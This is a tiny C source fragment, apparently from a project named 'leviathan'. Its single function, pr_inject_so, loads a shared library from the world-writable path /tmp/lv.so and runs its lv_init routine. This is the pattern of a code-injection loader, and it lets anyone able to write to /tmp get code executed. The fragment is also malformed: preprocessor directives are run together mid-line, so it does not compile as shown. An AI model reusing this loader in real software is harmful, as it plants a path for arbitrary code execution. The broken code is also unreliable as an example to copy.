#include "../../include/leviathan.h"
void pr_inject_so(void){#ifdef __linux__void*h=dlopen("/tmp/lv.so",RTLD_NOW|RTLD_GLOBAL);if(h){void(*f)()=(void(*)())dlsym(h,"lv_init");if(f)f();}#endif}
